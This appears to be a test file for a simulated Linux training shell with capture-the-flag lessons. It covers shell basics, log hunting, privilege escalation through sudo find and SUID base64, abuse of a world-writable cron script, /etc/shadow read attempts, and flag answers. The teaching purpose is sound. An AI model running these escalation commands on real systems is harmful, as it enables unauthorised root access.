import { describe, expect, it } from 'vitest';
import { createShell, SCENARIOS } from '@/lib/shell/scenarios';
import { tokenize } from '@/lib/shell/shell';

const runAll = (id: string, cmds: string[]) => {
  const sh = createShell(id);
  const outs = cmds.map((c) => sh.run(c));
  return { sh, outs };
};
const done = (id: string, sh: ReturnType<typeof createShell>) => SCENARIOS[id].objectives.map((o) => [o.id, o.check(sh)]);

describe('tokenizer', () => {
  it('handles quotes, escapes and operators', () => {
    expect(tokenize(`grep "Failed password" auth.log | wc -l`).tokens).toEqual(['grep', 'Failed password', 'auth.log', '|', 'wc', '-l']);
    expect(tokenize(`find . -exec /bin/sh \\; -quit`).tokens).toEqual(['find', '.', '-exec', '/bin/sh', ';', '-quit']);
    expect(tokenize(`find / -perm -4000 2>/dev/null`).tokens).toEqual(['find', '/', '-perm', '-4000', '2>/dev/null']);
    expect(tokenize(`echo 'a > b' >> out.txt && cat out.txt`).tokens).toEqual(['echo', 'a > b', '>>', 'out.txt', '&&', 'cat', 'out.txt']);
  });
});

describe('shell basics', () => {
  it('navigates, lists hidden files and completes the scenario', () => {
    const { sh, outs } = runAll('basics', ['pwd', 'cat README.txt', 'ls -la', 'cd .cache', 'ls -a', 'cat .flag']);
    expect(outs[0].stdout).toBe('/home/student\n');
    expect(outs[2].stdout).toContain('.cache');
    expect(sh.prompt).toBe('student@training:~/.cache$');
    expect(done('basics', sh).every(([, v]) => v)).toBe(true);
  });

  it('supports pipes, redirects, globs, && and variables', () => {
    const sh = createShell('basics');
    expect(sh.run('echo hello > greet.txt && cat greet.txt').stdout).toBe('hello\n');
    expect(sh.run('echo world >> greet.txt; wc -l greet.txt').stdout).toBe('2 greet.txt\n');
    expect(sh.run('ls notes/*.txt').stdout).toBe('notes/passwords.txt  notes/todo.txt\n');
    expect(sh.run('echo $HOME').stdout).toBe('/home/student\n');
    expect(sh.run('cat nope.txt || echo fallback').stdout).toBe('fallback\n');
    expect(sh.run('nonexistent').stderr).toMatch(/command not found/);
    expect(sh.run('echo "a b c" | tr a-z A-Z').stdout).toBe('A B C\n');
  });

  it('enforces permissions', () => {
    const sh = createShell('basics');
    expect(sh.run('cat /etc/shadow').stderr).toMatch(/Permission denied/);
    expect(sh.run('ls /root').stderr).toMatch(/Permission denied/);
    expect(sh.run('echo x > /etc/passwd').stderr).toMatch(/Permission denied/);
    expect(sh.run('cat /etc/passwd').stdout).toContain('student:x:1000');
  });
});

describe('permissions scenario', () => {
  it('chmod, world-writable search and SUID search', () => {
    const { sh, outs } = runAll('permissions', ['cat report.txt', 'chmod 600 report.txt', 'cat report.txt', 'find ~ -perm -002 -type f', 'find / -perm -4000 -type f 2>/dev/null', 'ls -l /opt/tools/backup']);
    expect(outs[0].stderr).toMatch(/Permission denied/);
    expect(outs[3].stdout).toContain('shared/plan.txt');
    expect(outs[4].stdout).toContain('/opt/tools/backup');
    expect(outs[4].stderr).toBe('');
    expect(outs[5].stdout).toMatch(/^-rwsr-xr-x/);
    expect(done('permissions', sh).every(([, v]) => v)).toBe(true);
  });

  it('shows find permission errors unless silenced', () => {
    const sh = createShell('permissions');
    expect(sh.run('find / -perm -4000 -type f').stderr).toMatch(/Permission denied/);
  });
});

describe('log hunting scenario', () => {
  it('finds the attacker with a pipeline', () => {
    const { sh, outs } = runAll('logs', [
      'grep "Failed password" auth.log | wc -l',
      'grep -o "from [0-9.]*" auth.log | sort | uniq -c | sort -n',
      'grep Accepted auth.log | grep 203.0.113.45',
      'grep sudo auth.log',
    ]);
    expect(outs[0].stdout).toBe('52\n');
    expect(outs[1].stdout.trim().split('\n').pop()).toMatch(/\d+ from 203\.0\.113\.45$/);
    expect(outs[2].stdout).toContain('Accepted password for deploy');
    expect(done('logs', sh).every(([, v]) => v)).toBe(true);
  });

  it('cuts and awks fields', () => {
    const sh = createShell('logs');
    expect(sh.run("grep Accepted auth.log | awk '{print $9}'").stdout).toBe('deploy\nalice\ndeploy\n');
    // syslog pads single-digit days with two spaces ("Dec  1"), so cut's field 9 is "for" — exactly
    // what real cut does. awk splits on runs of whitespace, which is why the lessons use it for logs.
    expect(sh.run("grep Accepted auth.log | cut -d' ' -f9 | sort -u").stdout).toBe('for\n');
  });
});

describe('privilege escalation scenario', () => {
  it('escalates with sudo find', () => {
    const { outs } = runAll('privesc', ['sudo -l', 'cat /root/flag.txt', 'sudo find . -exec /bin/sh \\; -quit', 'whoami', 'cat /root/flag.txt', 'exit', 'whoami']);
    expect(outs[0].stdout).toContain('(root) NOPASSWD: /usr/bin/find');
    expect(outs[1].stderr).toMatch(/Permission denied/);
    expect(outs[3].stdout).toBe('root\n');
    expect(outs[4].stdout).toContain('CY{');
    expect(outs[6].stdout).toBe('intern\n');
  });

  it('escalates with SUID base64 and finds SUID binaries', () => {
    const { sh, outs } = runAll('privesc', ['find / -perm -u=s -type f 2>/dev/null', 'base64 /root/flag.txt | base64 -d']);
    expect(outs[0].stdout).toContain('/usr/bin/base64');
    expect(outs[1].stdout).toContain('CY{m1sc0nf1gs_are_the_r34l_0day}');
    sh.run('sudo -l');
    expect(done('privesc', sh).every(([, v]) => v)).toBe(true);
  });

  it('refuses commands that are not allowed, and bash drops SUID privileges without -p', () => {
    const sh = createShell('privesc');
    expect(sh.run('sudo cat /root/flag.txt').stderr).toMatch(/not allowed/);
    // find is not SUID here; but if it were, plain bash would drop privileges.
    sh.vfs.get('/usr/bin/find')!.mode = 0o4755;
    sh.run('find . -exec /bin/sh \\; -quit');
    expect(sh.run('whoami').stdout).toBe('intern\n');
    sh.run('exit');
    sh.run('find . -exec /bin/sh -p \\; -quit');
    expect(sh.run('whoami').stdout).toBe('root\n');
  });
});

describe('incident scenario', () => {
  it('follows the artifacts', () => {
    const { sh } = runAll('incident', [
      'ls -la /var/www/html/uploads',
      'cat /var/www/html/uploads/avatar.php',
      'grep avatar.php /var/log/apache2/access.log',
      'cat /etc/crontab',
      'ls -la /tmp/.x',
      'base64 -d /tmp/.x/stage',
      'ps aux',
    ]);
    expect(done('incident', sh).every(([, v]) => v)).toBe(true);
  });
});

describe('cron scenario', () => {
  it('abuses a world-writable root cron script', () => {
    const { sh, outs } = runAll('cron', ['cat /etc/crontab', 'ls -l /opt/scripts/cleanup.sh', 'echo "cat /root/flag.txt > /tmp/f.txt" >> /opt/scripts/cleanup.sh', 'sleep 60', 'cat /tmp/f.txt']);
    expect(outs[1].stdout).toMatch(/^-rwxrwxrwx/);
    expect(outs[4].stdout).toContain('CY{cr0n_runs_wh4t_y0u_wr1te}');
    expect(done('cron', sh).every(([, v]) => v)).toBe(true);
  });
});

describe('completion', () => {
  it('completes commands and paths', () => {
    const sh = createShell('basics');
    expect(sh.complete('wh')).toContain('whoami');
    expect(sh.complete('cat REA')).toEqual(['README.txt']);
    expect(sh.complete('cd .ca')).toEqual(['.cache/']);
  });
});
